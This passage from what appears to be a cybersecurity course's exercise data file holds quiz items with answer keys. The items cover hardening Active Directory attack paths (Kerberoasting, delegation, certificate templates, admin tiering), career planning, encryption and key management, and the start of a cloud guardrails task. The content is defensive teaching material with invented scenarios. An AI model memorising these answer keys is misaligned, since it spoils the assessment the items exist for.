          { id: "remove", label: "Take out of Domain Admins, give only the rights it needs and set a long random password (25+ characters)" },
          { id: "gmsa", label: "Replace with a group managed service account so AD rotates the password" },
          { id: "disable", label: "Confirm it is unused, then disable it and remove its SPN" },
          { id: "never", label: "Set the password to never expire" },
        ],
        answer: { sql: "remove", web: "gmsa", print: "disable" },
        explanation:
          "Lesson 3: Kerberoasting cracks a service account's password offline, so remove excess privilege and use long random passwords or gMSAs, and retire accounts nobody owns. A never-expiring password makes the risk worse.",
      },
      {
        id: "tiers",
        kind: "multi",
        lesson: 4,
        prompt: "Which changes cut the privileged groups and protect admin accounts? Pick all that apply.",
        options: [
          { id: "review", label: "Review each Domain Admins member, record a reason and remove anyone without one, including leavers" },
          { id: "two", label: "Give every administrator a separate admin account with no email or internet access" },
          { id: "delegate", label: "Delegate specific tasks, such as password resets for one OU, instead of adding the help desk to Domain Admins" },
          { id: "protected", label: "Put admin accounts in Protected Users and deny their interactive logon on lower-tier machines, after testing" },
          { id: "all", label: "Add the help desk to Domain Admins so password resets stop failing" },
          { id: "same", label: "Keep one account for email and administration to avoid confusion" },
        ],
        answer: ["review", "two", "delegate", "protected"],
        explanation:
          "Lesson 4: cut the privileged groups to what is needed, use separate admin accounts, delegate narrow tasks and protect admin accounts. Widening Domain Admins or sharing one account for everything rebuilds the original risk.",
      },
      {
        id: "events",
        kind: "table",
        lesson: 5,
        prompt: "Match each thing you want to see to the Windows event that records it. Pick one event for every cell.",
        columns: ["Event"],
        rows: [
          { id: "member", label: "A member is added to a privileged security group", cells: [{ id: "member", column: "Event" }] },
          { id: "clear", label: "Someone clears the audit log", cells: [{ id: "clear", column: "Event" }] },
          { id: "tickets", label: "A burst of service ticket requests from one account", cells: [{ id: "tickets", column: "Event" }] },
        ],
        options: [
          { id: "e4728", label: "4728 / 4732 / 4756" },
          { id: "e1102", label: "1102" },
          { id: "e4769", label: "4769" },
          { id: "e4740", label: "4740" },
        ],
        answer: { member: "e4728", clear: "e1102", tickets: "e4769" },
        explanation:
          "Lesson 5: 4728, 4732 and 4756 record group membership additions, 1102 means the audit log was cleared and 4769 is a service ticket request. 4740 is an account lockout.",
      },
      {
        id: "monitoring",
        kind: "multi",
        lesson: 5,
        prompt: "What goes on the monitoring plan for the board? Pick all that apply.",
        options: [
          { id: "group", label: "Alert on any change to Domain Admins and other privileged groups, especially outside change windows" },
          { id: "retention", label: "Send DC logs to the SIEM and keep them for much longer than 3 days" },
          { id: "baseline", label: "Record a baseline of who is in each privileged group so a change stands out" },
          { id: "gpo", label: "Restrict who can edit Group Policy and treat a GPO change as a change to be approved" },
          { id: "everyfail", label: "Page the on-call engineer for every single failed sign-in" },
          { id: "nolog", label: "Turn off audit logging on DCs to save disk space" },
        ],
        answer: ["group", "retention", "baseline", "gpo"],
        explanation:
          "Lesson 5: high-value alerts such as privileged group changes, central logs with long retention, baselines and GPO change control. Alerting on every failed sign-in buries the signal in noise, and switching logging off removes the evidence.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "active-directory-attack-paths-and-tiering",
    slug: "break-the-shortest-path-to-domain-admin",
    ticket: {
      id: "CHG-4058",
      title: "Break the Shortest Path to Domain Admin",
      priority: "High",
      from: "Marcus Lee, Internal Auditor",
      request:
        "Our attack path graph shows a regular user reaching Domain Admin in four hops. Remove the weakest links without breaking the business.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the path from the graph, the delegation and template findings and the logon report.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Attack path result\n\nHi,\nWith written approval, the security team collected data from corp.example and ran the attack path analysis. The graph is below, together with other findings. I want the shortest route closed first, and proof that it is closed.\nThanks, Marcus",
      },
      {
        id: "path",
        title: "Shortest path from Domain Users to Domain Admins (graph output)",
        kind: "table",
        body:
          "Hop | From | Relationship | To\n1 | jlee (help desk user) | Can reset the password of | svc-backup\n2 | svc-backup | Local administrator on | app01\n3 | app01 | Has a session of | a Domain Admin\n4 | Domain Admin | Member of | Domain Admins\n\nThe same edge (help desk group can reset passwords) appears in 212 of the 340 paths found.",
      },
      {
        id: "findings",
        title: "Other findings from the review",
        kind: "table",
        body:
          "Item | Finding\nsvc-report | User account with an SPN, password from 2017, Event 4769 shows RC4 requests for it\nold-app01 | Member server trusted for unconstrained delegation\nms-DS-MachineAccountQuota | 10\nTemplate WebServer-Custom | Enrollee supplies subject; Authenticated Users can enrol; no manager approval\nT0 administrators | Sign in to file servers and app servers",
      },
    ],
    parts: [
      {
        id: "roast",
        kind: "multi",
        lesson: 1,
        prompt: "How do you deal with svc-report, a user account with an SPN, an old password and RC4 ticket requests? Pick all that apply.",
        options: [
          { id: "gmsa", label: "Replace it with a group managed service account where the application supports it" },
          { id: "long", label: "Otherwise set a long random password (25 or more characters) and allow only AES" },
          { id: "spn", label: "Remove SPNs that are no longer needed" },
          { id: "honey", label: "Add a honeypot service account and alert on any ticket request for it" },
          { id: "admin", label: "Add it to Domain Admins so it never hits a permission error" },
          { id: "age", label: "Do nothing, because a password changed recently cannot be weak" },
        ],
        answer: ["gmsa", "long", "spn", "honey"],
        explanation:
          "Lesson 1: Kerberoasting cracks the service ticket offline, so make the password impossible to guess (gMSA or 25+ characters), use AES, remove spare SPNs and watch for requests with a decoy. Privileged group membership turns one cracked password into a domain takeover.",
      },
      {
        id: "detect",
        kind: "single",
        lesson: 1,
        prompt: "Which log signal best suggests Kerberoasting?",
        options: [
          { id: "a", label: "Event 4769 with RC4 encryption (0x17) for a user-account SPN, or one account requesting tickets for many SPNs in a short time" },
          { id: "b", label: "Event 4740 (account locked out) for many accounts" },
          { id: "c", label: "Event 1102 (audit log cleared)" },
          { id: "d", label: "Event 4720 (a user account was created)" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: Kerberoasting causes no failed logons, so look for service ticket requests (4769), especially RC4, or one account asking for many different SPNs.",
      },
      {
        id: "delegation",
        kind: "table",
        lesson: 2,
        prompt: "Choose the fix for each delegation finding. Pick one fix for every cell.",
        columns: ["Fix"],
        rows: [
          { id: "old", label: "old-app01 is trusted for unconstrained delegation", cells: [{ id: "old", column: "Fix" }] },
          { id: "quota", label: "ms-DS-MachineAccountQuota is 10", cells: [{ id: "quota", column: "Fix" }] },
          { id: "t0", label: "Tier 0 admin accounts can be delegated", cells: [{ id: "t0", column: "Fix" }] },
        ],
        options: [
          { id: "constrained", label: "Remove unconstrained delegation; use constrained delegation or RBCD, or redesign the application" },
          { id: "zero", label: "Set it to 0 and give computer-join permission to a named group" },
          { id: "sensitive", label: "Mark them sensitive and cannot be delegated and add to Protected Users, after testing" },
          { id: "allow", label: "Leave as is, because domain controllers need delegation" },
        ],
        answer: { old: "constrained", quota: "zero", t0: "sensitive" },
        explanation:
          "Lesson 2: only domain controllers should be trusted for unconstrained delegation, the quota should be 0 with a named group allowed to join computers, and Tier 0 accounts should be marked as not delegable. Test Protected Users first because it disables NTLM and RC4 for the member.",
      },
      {
        id: "adcs",
        kind: "multi",
        lesson: 3,
        prompt: "Template WebServer-Custom lets the requester supply the subject, and Authenticated Users can enrol with no approval. What is true and what should you do? Pick all that apply.",
        options: [
          { id: "esc1", label: "It matches the ESC1 pattern: an ordinary user could request a certificate naming a Domain Admin" },
          { id: "perms", label: "Restrict who can enrol, turn off Enrollee supplies subject unless needed, and add CA manager approval" },
          { id: "unpub", label: "Unpublish templates nobody uses and check who has Write or Full Control on the templates and the CA" },
          { id: "revoke", label: "If a user is compromised, revoke the certificates issued to them as well as resetting the password" },
          { id: "fine", label: "It is safe because certificates are not used to log on" },
          { id: "password", label: "Resetting the password makes a certificate that names the user stop working" },
        ],
        answer: ["esc1", "perms", "unpub", "revoke"],
        explanation:
          "Lesson 3: a certificate can be used to log on, so a certificate naming a privileged user is as good as the password and stays valid after a password reset. Audit enrolment rights, subject settings, approval and permissions, and revoke certificates after a compromise.",
      },
      {
        id: "chokepoint",
        kind: "single",
        lesson: 4,
        prompt: "Hop 1 (help desk can reset the password of svc-backup) appears in 212 of 340 paths. Which change should you make first?",
        options: [
          { id: "a", label: "Remove the unneeded password reset right (the choke point), then collect again and compare the path count" },
          { id: "b", label: "Monitor the Domain Admin session on app01 more closely and change nothing else" },
          { id: "c", label: "Fix the longest and most dramatic path first" },
          { id: "d", label: "Reset jlee's password and treat the path as closed" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: rank by how many paths an edge supports and fix the choke point. Collect again and record the path count before and after to prove it worked.",
      },
      {
        id: "fixpath",
        kind: "order",
        lesson: 4,
        prompt: "Put the work on this graph in a sensible order.",
        items: [
          { id: "recollect", label: "Collect again and compare the path counts" },
          { id: "approval", label: "Get written approval and run the collector from a managed admin workstation in a quiet period" },
          { id: "rank", label: "Mark Tier 0 assets as high value, run the analysis and rank the edges by how many paths use them" },
          { id: "fix", label: "Remove the top choke point (the reset right), then take svc-backup out of the local Administrators group on app01" },
          { id: "schedule", label: "Repeat on a schedule and protect the data set as Tier 0 data" },
        ],
        answer: ["approval", "rank", "fix", "recollect", "schedule"],
        explanation:
          "Lesson 4: collection needs authorisation and is noisy, so schedule and announce it. Rank before you fix, re-run to prove the paths are gone and repeat because the graph changes over time.",
      },
      {
        id: "tiering",
        kind: "multi",
        lesson: 5,
        prompt: "Tier 0 administrators sign in to file servers and app servers, which is why app01 holds a Domain Admin session. Which controls restore the rule? Pick all that apply.",
        options: [
          { id: "accounts", label: "Separate admin accounts per tier, with no mailbox and no internet access" },
          { id: "paw", label: "Privileged access workstations built from a clean managed image for administration only" },
          { id: "deny", label: "Deny log on locally and through Remote Desktop Services for Tier 0 accounts on Tier 1 and Tier 2 computers" },
          { id: "silo", label: "An authentication policy and silo, in audit mode first, then enforced, plus a documented break-glass account" },
          { id: "email", label: "Let administrators read email on the PAW as long as it is only occasional" },
          { id: "sameLocal", label: "Use the same local administrator password on every server for convenience" },
        ],
        answer: ["accounts", "paw", "deny", "silo"],
        explanation:
          "Lesson 5: keep credentials inside their tier with separate accounts, PAWs, logon deny rights and silos, and alert on Tier 0 sign-ins elsewhere (event 4624). One exception, such as email on the PAW, restores the attack path. Windows LAPS gives each computer its own local administrator password.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cybersecurity-careers-and-certification",
    slug: "plan-your-first-security-role",
    ticket: {
      id: "REQ-4068",
      title: "Plan Your First Security Role",
      priority: "Normal",
      from: "Ben Alvarez, Security Team Lead",
      request:
        "We have a junior analyst opening. Show how a candidate with your background would present themselves: the role you target, the certification you choose, your portfolio, your interview answers and your study plan.",
      requirements: [
        "Use the evidence on this page: the job posting, the candidate's background and the portfolio drafts.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "posting",
        title: "Job posting: Junior Security Analyst",
        kind: "note",
        body:
          "Duties: watch alerts in the SIEM, triage them, escalate real incidents, write short incident notes.\nWe look for: networking and Windows or Linux fundamentals, log reading, some scripting, clear writing, calm communication.\nNice to have: CompTIA Security+ or similar.",
      },
      {
        id: "background",
        title: "Candidate background",
        kind: "note",
        body:
          "Two years on an IT help desk (accounts, patching, basic hardening). Completed the CyberDrill course. Has a home lab on their own computer. No security job yet. Budget for one exam this year.",
      },
      {
        id: "drafts",
        title: "Portfolio drafts",
        kind: "table",
        body:
          "Draft | State\nPhishing email investigation in the home lab, with incident report | Complete; screenshots show a real work email address\nDetection for repeated failed logons, tested in the lab | Complete, with goal, environment, steps, findings and lessons\nCopy of a public walkthrough for a training machine, presented as own work | Complete\nPython script that parses authentication logs | Half finished\nNotes from the previous employer's internal ticket system | Complete",
      },
    ],
    parts: [
      {
        id: "roles",
        kind: "single",
        lesson: 1,
        prompt: "Which role is the most common entry point into security and matches the posting?",
        options: [
          { id: "a", label: "SOC analyst, tier 1: watching and triaging alerts in a SIEM and escalating real incidents" },
          { id: "b", label: "Senior penetration tester" },
          { id: "c", label: "Chief information security officer" },
          { id: "d", label: "Lead digital forensics investigator" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a tier 1 SOC analyst is the most common entry-level security role. Senior and specialist roles usually need an operational base first.",
      },
      {
        id: "applications",
        kind: "multi",
        lesson: 1,
        prompt: "How should the candidate search for a first job? Choose all that apply.",
        options: [
          { id: "read", label: "Read the duties in postings, not only the titles, because titles vary between employers" },
          { id: "it", label: "Also apply to IT roles with security duties, which are a common route into security" },
          { id: "count", label: "Count which duties and tools postings ask for most and compare them with what they have studied" },
          { id: "title", label: "Apply only to roles titled \"security analyst\"" },
          { id: "senior", label: "Aim straight for senior specialist roles" },
          { id: "tools", label: "List every tool they have heard of, whether or not they can explain it" },
        ],
        answer: ["read", "it", "count"],
        explanation:
          "Lesson 1: read duties, treat IT roles with security duties as a valid route, and use posting counts to find your gaps. Applying only by title, skipping the operational base, and listing tools you cannot explain are the mistakes the lesson names.",
      },
      {
        id: "cert-fit",
        kind: "table",
        lesson: 2,
        prompt: "Match each certification to what it fits.",
        columns: ["Certification", "Fit"],
        rows: [
          { id: "secplus", label: "CompTIA Security+", cells: [{ id: "secplus", column: "Fit" }] },
          { id: "cysa", label: "CompTIA CySA+", cells: [{ id: "cysa", column: "Fit" }] },
          { id: "cissp", label: "(ISC)2 CISSP", cells: [{ id: "cissp", column: "Fit" }] },
          { id: "oscp", label: "OSCP or CEH", cells: [{ id: "oscp", column: "Fit" }] },
        ],
        options: [
          { id: "entry", label: "Widely recognised entry-level certification, often named in junior postings" },
          { id: "analyst", label: "A step up focused on analyst work, once you have some experience or deep lab practice" },
          { id: "senior", label: "Senior, management-oriented, needs several years of paid security experience" },
          { id: "offensive", label: "Offensive, for people targeting penetration testing" },
        ],
        answer: { secplus: "entry", cysa: "analyst", cissp: "senior", oscp: "offensive" },
        explanation:
          "Lesson 2: Security+ is the common entry certification, CySA+ is the analyst step up, CISSP has an experience requirement so it is not an entry target, and offensive certifications suit penetration testing targets only.",
      },
      {
        id: "cert-choice",
        kind: "single",
        lesson: 2,
        prompt: "The candidate has one exam in the budget and wants a SOC analyst role. What is the sensible choice?",
        options: [
          { id: "a", label: "Security+ first, with the exam objectives as the syllabus, and CySA+ later" },
          { id: "b", label: "CISSP now, because it is the most respected" },
          { id: "c", label: "Several entry-level badges, to make the CV longer" },
          { id: "d", label: "OSCP, because attackers know the most" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: choose by target role, postings and budget. One well-chosen certification plus demonstrable labs beats a list of badges, and an advanced certification with an experience requirement you cannot meet is a mistake.",
      },
      {
        id: "study",
        kind: "multi",
        lesson: 2,
        prompt: "How should the candidate prepare for the exam? Choose all that apply.",
        options: [
          { id: "objectives", label: "Download the exam objectives and tick off what the course covered" },
          { id: "official", label: "Use official or reputable study resources" },
          { id: "practice", label: "Book the exam only when practice questions are consistently passing" },
          { id: "renew", label: "Check the renewal requirements and what they cost over time" },
          { id: "dumps", label: "Use exam dumps (leaked questions) to save time" },
          { id: "price", label: "Rely on a price remembered from a forum, without checking the vendor's website" },
        ],
        answer: ["objectives", "official", "practice", "renew"],
        explanation:
          "Lesson 2: the objectives are the real syllabus, dumps breach exam rules and teach nothing, renewal has a cost, and details such as prices must be checked on the vendor's own site.",
      },
      {
        id: "portfolio",
        kind: "table",
        lesson: 3,
        prompt: "Decide what to do with each portfolio draft.",
        columns: ["Draft", "Action"],
        rows: [
          { id: "phish", label: "Phishing investigation (screenshots show a real work email address)", cells: [{ id: "phish", column: "Action" }] },
          { id: "detect", label: "Failed-logon detection with goal, environment, steps, findings and lessons", cells: [{ id: "detect", column: "Action" }] },
          { id: "copy", label: "Copied public walkthrough presented as own work", cells: [{ id: "copy", column: "Action" }] },
          { id: "script", label: "Half-finished log-parsing script", cells: [{ id: "script", column: "Action" }] },
          { id: "ticket", label: "Notes from the previous employer's ticket system", cells: [{ id: "ticket", column: "Action" }] },
        ],
        options: [
          { id: "sanitise", label: "Include after removing the sensitive details" },
          { id: "include", label: "Include as it is" },
          { id: "finish", label: "Finish it first, or leave it out" },
          { id: "leave", label: "Leave it out: it is not your own work" },
          { id: "never", label: "Never publish: it is a real employer's material" },
        ],
        answer: { phish: "sanitise", detect: "include", copy: "leave", script: "finish", ticket: "never" },
        explanation:
          "Lesson 3: sanitise screenshots before sharing, show complete write-ups in the goal, environment, steps, findings and lessons structure, never present a walkthrough as your own, do not leave projects half finished, and never publish a real employer's material.",
      },
      {
        id: "portfolio-form",
        kind: "multi",
        lesson: 3,
        prompt: "What makes a portfolio strong? Choose all that apply.",
        options: [
          { id: "few", label: "A few clear, complete write-ups rather than many thin ones" },
          { id: "why", label: "Explaining why, not only listing the steps" },
          { id: "own", label: "Using only your own lab, course exercises and legal training platforms" },
          { id: "secrets", label: "Keeping passwords, keys and real personal data out of anything you publish" },
          { id: "volume", label: "As many items as possible, even unfinished ones" },
          { id: "real", label: "Testing a real company's website to show a real finding" },
        ],
        answer: ["few", "why", "own", "secrets"],
        explanation:
          "Lesson 3: quality beats volume, explain your reasoning, and only use systems you own or that are built for practice. Never test systems without written permission.",
      },
      {
        id: "interview",
        kind: "table",
        lesson: 4,
        prompt: "Match each interview question to the way to answer it.",
        columns: ["Question", "Approach"],
        rows: [
          { id: "q-phish", label: "\"An analyst reports a user clicked a phishing link. What do you do?\"", cells: [{ id: "q-phish", column: "Approach" }] },
          { id: "q-mistake", label: "\"Tell me about a time you made a mistake.\"", cells: [{ id: "q-mistake", column: "Approach" }] },
          { id: "q-sym", label: "\"What is the difference between symmetric and asymmetric encryption?\"", cells: [{ id: "q-sym", column: "Approach" }] },
        ],
        options: [
          { id: "lifecycle", label: "Walk through identify, contain, investigate, eradicate, recover and learn, saying what you would check and escalate" },
          { id: "star", label: "Situation, task, action, result" },
          { id: "fund", label: "Explain the fundamental clearly and show how it applies" },
          { id: "bluff", label: "Give a confident answer even if you are guessing" },
        ],
        answer: { "q-phish": "lifecycle", "q-mistake": "star", "q-sym": "fund" },
        explanation:
          "Lesson 4: scenario questions get the response lifecycle, behavioural questions get situation, task, action, result, and technical questions test fundamentals. Showing how you would apply them beats reciting definitions.",
      },
      {
        id: "interview-do",
        kind: "multi",
        lesson: 4,
        prompt: "The candidate does not know an answer in the interview, and is asked if they have questions. Which responses are right? Choose all that apply.",
        options: [
          { id: "dontknow", label: "Say \"I do not know, but here is how I would find out\"" },
          { id: "cv", label: "Be ready to explain every tool or project on the CV" },
          { id: "ask", label: "Ask how the team handles alerts, what training is offered and how on-call works" },
          { id: "research", label: "Research the employer and the data rules that apply to them beforehand" },
          { id: "bluff", label: "Bluff, because admitting a gap looks weak" },
          { id: "criticise", label: "Explain why the last employer was bad at security" },
        ],
        answer: ["dontknow", "cv", "ask", "research"],
        explanation:
          "Lesson 4: admitting a gap and showing how you would find out beats bluffing, know your own CV, do due diligence and prepare questions. Criticising a past employer and claiming experience you do not have are named mistakes.",
      },
      {
        id: "plan",
        kind: "order",
        lesson: 5,
        prompt: "Put the steps of the candidate's learning plan in order.",
        items: [
          { id: "review", label: "Review the plan every quarter and adjust it" },
          { id: "practise", label: "Practise in the lab and write up the results" },
          { id: "goals", label: "Set one or two goals for six months, each with a deliverable" },
          { id: "sources", label: "Choose trusted sources to read weekly, such as vendor documentation, NIST, MITRE ATT&CK or CISA advisories" },
        ],
        answer: ["goals", "sources", "practise", "review"],
        explanation:
          "Lesson 5: write goals with deliverables, pick trustworthy sources, keep practising in a lab so skills do not fade, and review the plan each quarter. Specialise gradually rather than learning everything at once.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "encryption-and-key-management",
    slug: "plan-encryption-for-customer-data",
    ticket: {
      id: "CHG-4050",
      title: "Plan Encryption for Customer Data",
      priority: "Normal",
      from: "Tomas Novak, Web Team Lead",
      request:
        "Customer data is stored unencrypted on disk and in backups. Plan where encryption is needed, which methods to use, who controls the keys and how certificates will be tracked.",
      requirements: [
        "Use the evidence on this page: Tomas's note, the data inventory and the certificate list.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Tomas's note",
        kind: "email",
        body:
          "Subject: Encrypting customer data\n\nHi,\nA customer's security team asked how we protect their data and I could not answer well. Our customer database sits on a server disk with no encryption. I was told turning on encryption at rest would make us safe from hackers. I also found the database key in our application's config file in the code repository. Can you plan this properly, including who holds the keys?\nThanks, Tomas",
      },
      {
        id: "inventory",
        title: "Data inventory",
        kind: "table",
        body:
          "Item | Where it is | Today\nCustomer database (names, emails, order history) | SQL database on server DB-01 | Data files unencrypted; the app reads them as normal\nApp to database traffic | Between the web servers and DB-01 across the office network | Plain, no TLS\nPublic website | Load balancer | Still accepts TLS 1.0 and 1.1\nNightly backups | File share on a NAS | Unencrypted; restore never tested\nSupport laptops | 12 laptops with customer exports | No disk encryption; recovery keys not stored anywhere\nMarketing images | Cloud storage | Provider default encryption\nPayment contract | Processor's requirements | Cardholder keys must be held in FIPS 140 validated hardware",
      },
      {
        id: "certs",
        title: "Certificate list kept in Tomas's calendar",
        kind: "table",
        body:
          "Certificate | Expires | Notes\nwww.example.com | In 12 days | Reminder is only in Tomas's personal calendar\nportal.example.com | In 3 months | Wildcard, copied to nine servers\napi-internal | Unknown | Self-signed, used in production\n14 others | Not recorded | Nobody sure who owns them",
      },
    ],
    parts: [
      {
        id: "states",
        kind: "table",
        lesson: 1,
        prompt: "Pick the state of the data for each item in the inventory.",
        columns: ["Item", "State"],
        rows: [
          { id: "files", label: "Customer database files on the DB-01 disk", cells: [{ id: "files", column: "State" }] },
          { id: "wire", label: "Queries travelling from the web servers to DB-01", cells: [{ id: "wire", column: "State" }] },
          { id: "memory", label: "A customer record loaded into the app's memory while an order is processed", cells: [{ id: "memory", column: "State" }] },
          { id: "backup", label: "Last night's backup file on the NAS", cells: [{ id: "backup", column: "State" }] },
        ],
        options: [
          { id: "rest", label: "At rest" },
          { id: "transit", label: "In transit" },
          { id: "use", label: "In use" },
          { id: "none", label: "Not covered by any of these" },
        ],
        answer: { files: "rest", wire: "transit", memory: "use", backup: "rest" },
        explanation:
          "Lesson 1: data at rest is stored on disks and in backups, data in transit moves across a network, and data in use is being processed in memory, where it is normally unencrypted.",
      },
      {
        id: "safe",
        kind: "single",
        lesson: 1,
        prompt: "Tomas says turning on encryption at rest will make the data safe from hackers. What is the accurate answer?",
        options: [
          { id: "a", label: "It protects against stolen disks, discarded hardware and raw storage being read, but a hacker who signs in as an authorised user or through the app still sees plain data." },
          { id: "b", label: "He is right: once the disk is encrypted, no attacker can read the data." },
          { id: "c", label: "Encryption at rest also protects availability, so a lost key does no harm." },
          { id: "d", label: "It protects the data in transit as well, so TLS is not needed." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: encryption at rest does not stop an attacker who signs in as a legitimate user, because the system decrypts for authorised sessions. It protects confidentiality, not availability, and a lost key means lost data.",
      },
      {
        id: "tls",
        kind: "multi",
        lesson: 1,
        prompt: "Which changes cover the data in transit? Choose all that apply.",
        options: [
          { id: "dbtls", label: "Turn on TLS between the web servers and the database" },
          { id: "lb", label: "Allow only TLS 1.2 and 1.3 on the load balancer, and retire TLS 1.0 and 1.1" },
          { id: "vpn", label: "Use SSH for remote administration instead of plain remote protocols" },
          { id: "trusted", label: "Leave internal traffic unencrypted because the office network is trusted" },
          { id: "tde", label: "Enable transparent data encryption, which encrypts data files on the disk" },
        ],
        answer: ["dbtls", "lb", "vpn"],
        explanation:
          "Lesson 1: TLS and SSH protect data in transit, and old protocol versions are retired. Believing the internal network is trusted is a common mistake, and TDE protects stored files, not traffic.",
      },
      {
        id: "methods",
        kind: "table",
        lesson: 2,
        prompt: "Match each need to the method that fits it.",
        columns: ["Need", "Method"],
        rows: [
          { id: "laptops", label: "Customer exports on 12 support laptops that could be lost or stolen", cells: [{ id: "laptops", column: "Method" }] },
          { id: "dbfiles", label: "Database files and database backups, without changing the application", cells: [{ id: "dbfiles", column: "Method" }] },
          { id: "cards", label: "Specific fields that even database administrators must not read", cells: [{ id: "cards", column: "Method" }] },
          { id: "report", label: "A customer report that will be emailed to a partner", cells: [{ id: "report", column: "Method" }] },
        ],
        options: [
          { id: "fde", label: "Full-disk encryption such as BitLocker" },
          { id: "tde", label: "Transparent data encryption (TDE)" },
          { id: "column", label: "Column-level or application-level encryption" },
          { id: "file", label: "File encryption or an encrypted archive" },
          { id: "homemade", label: "A home-made scrambling routine" },
        ],
        answer: { laptops: "fde", dbfiles: "tde", cards: "column", report: "file" },
        explanation:
          "Lesson 2: full-disk encryption protects a lost or stolen device, TDE encrypts database files and backups transparently, column-level encryption can keep fields from administrators, and file encryption protects items that travel. Home-made algorithms are never the answer; use standard ones such as AES.",
      },
      {
        id: "keyhome",
        kind: "single",
        lesson: 3,
        prompt: "The database key is in the application's config file in the code repository. What is the right response?",
        options: [
          { id: "a", label: "Treat the key as exposed: move it out of the repository into a key management service or secrets manager, rotate it, and work out what it protected." },
          { id: "b", label: "Delete the line from the config file and keep using the same key." },
          { id: "c", label: "Rename the config file so that it is harder to find." },
          { id: "d", label: "Leave it, because the repository is private." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: keys are stored apart from the data they protect, and a key committed to a repository gives no protection. Rotate a key after any suspected exposure; deleting the line leaves the key in the history.",
      },
      {
        id: "lifecycle",
        kind: "order",
        lesson: 3,
        prompt: "Put the life of a key in order.",
        items: [
          { id: "rotate", label: "Rotate on a schedule and after any suspected exposure" },
          { id: "destroy", label: "Destroy the retired key so its data is unrecoverable" },
          { id: "generate", label: "Generate it from a cryptographically secure random source" },
          { id: "use", label: "Allow only the services that need it to use it, and log every use" },
          { id: "retire", label: "Retire it when no data needs it any more" },
          { id: "store", label: "Store it apart from the data it protects" },
        ],
        answer: ["generate", "store", "use", "rotate", "retire", "destroy"],
        explanation:
          "Lesson 3: a key is generated, stored, used with least privilege, rotated, retired and finally destroyed. Back up keys securely along the way, because the only copy being lost destroys the data.",
      },
      {
        id: "keyhold",
        kind: "table",
        lesson: 4,
        prompt: "Choose who controls the key for each data set, using the data inventory.",
        columns: ["Data", "Key approach"],
        rows: [
          { id: "images", label: "Marketing images (low risk)", cells: [{ id: "images", column: "Key approach" }] },
          { id: "customers", label: "Customer database (Restricted, needs our own rotation and audit)", cells: [{ id: "customers", column: "Key approach" }] },
          { id: "cardkeys", label: "Cardholder keys that the payment contract says must be in FIPS 140 validated hardware", cells: [{ id: "cardkeys", column: "Key approach" }] },
        ],
        options: [
          { id: "provider", label: "Provider-managed key" },
          { id: "cmk", label: "Customer-managed key in a key management service" },
          { id: "hsm", label: "Hardware security module (HSM)" },
          { id: "sheet", label: "A spreadsheet kept by the web team" },
        ],
        answer: { images: "provider", customers: "cmk", cardkeys: "hsm" },
        explanation:
          "Lesson 4: start with provider-managed keys for low-risk data, use customer-managed keys for Restricted data where you need your own rotation and audit, and use an HSM where a regulation or contract requires one. Do not buy an HSM for a problem a KMS solves.",
      },
      {
        id: "keyaccess",
        kind: "multi",
        lesson: 4,
        prompt: "Which rules should apply to the key service itself? Choose all that apply.",
        options: [
          { id: "separate", label: "Separate the people who administer the key service from the services that use keys" },
          { id: "mfa", label: "Protect key administrators with MFA and privileged access controls" },
          { id: "alert", label: "Alert on key deletion and key policy changes" },
          { id: "wait", label: "Keep key deletion protection and its waiting period switched on" },
          { id: "all", label: "Give every administrator full access to the key service" },
          { id: "nowait", label: "Turn off deletion protection so mistakes are easy to fix" },
        ],
        answer: ["separate", "mfa", "alert", "wait"],
        explanation:
          "Lesson 4: access to keys is a privileged function, so it is separated, protected with MFA and PAM, and monitored. Disabling deletion protection or waiting periods removes the safety net.",
      },
      {
        id: "certs",
        kind: "multi",
        lesson: 5,
        prompt: "Which actions belong in the certificate plan? Choose all that apply.",
        options: [
          { id: "inventory", label: "Keep an inventory with owner, name, issuer, expiry date and where each certificate is installed" },
          { id: "alerts", label: "Alert at 30, 14 and 7 days before expiry, sent to a team mailbox" },
          { id: "acme", label: "Automate issuing and renewal with ACME where possible" },
          { id: "newkey", label: "Generate a new key pair at renewal and stop spreading one wildcard certificate across nine servers" },
          { id: "selfsigned", label: "Keep the self-signed certificate in production because it works" },
          { id: "calendar", label: "Keep expiry dates in one person's calendar" },
        ],
        answer: ["inventory", "alerts", "acme", "newkey"],
        explanation:
          "Lesson 5: unknown certificates cause outages, so keep an inventory, alert before expiry to a shared mailbox, automate renewal with ACME, and protect private keys. Avoid wildcard certificates spread across many servers, and never accept self-signed certificates in production.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cloud-security-posture-and-architecture",
    slug: "add-guardrails-to-a-new-cloud-landing-zone",
    ticket: {
      id: "REQ-4063",
      title: "Add Guardrails to a New Cloud Landing Zone",
      priority: "High",
      from: "Priya Raman, Cloud Platform Lead",
      request:
        "Three teams onboard to a new cloud account next week. Define the guardrails, say how the infrastructure templates will be scanned and blocked, and review the cross-account trusts before launch.",
      requirements: [
        "Use the evidence on this page: the posture report, the template scan results and the cross-account trust list.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "posture",
        title: "Posture tool findings from the old account",
        kind: "table",
        body:
          "Finding | Resource | Context\nStorage open to the internet | test-samples bucket | Sample data only, no customer data\nDatabase reachable from the internet | orders-db | Holds customer data; reachable from a role with admin rights\nResource missing the owner tag | scratch-vm-02 | No data\nAccess key not used for 14 months | build-user | Read-only permissions",
      },
      {
        id: "template",
        title: "Terraform scan results for the teams' first templates (invented example)",
        kind: "log",
        body:
